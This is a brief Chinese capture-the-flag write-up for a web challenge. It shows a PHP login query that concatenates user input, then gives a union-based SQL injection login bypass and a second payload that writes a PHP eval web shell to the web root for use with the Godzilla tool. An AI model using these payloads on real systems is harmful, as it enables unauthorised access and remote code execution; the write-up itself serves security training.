# dmsj_web301

查看源码中的 `checklogin.php` 文件可知 sql 查询语句

```php
$sql="select sds_password from sds_user where sds_username='".$username."' order by id limit 1;";
```

注入点在 `$username`

使用如下内容即可登录获取 FLAG

```
账号：-1' union select 1#
密码：1
```

或者使用如下内容注入木马，使用 `godzilla` 连接 `IP:PORT/shell.php`

```
账号：-1' union select "<?php eval($_POST['cmd']);?>" into outfile "/var/www/html/shell.php"#
密码：1
```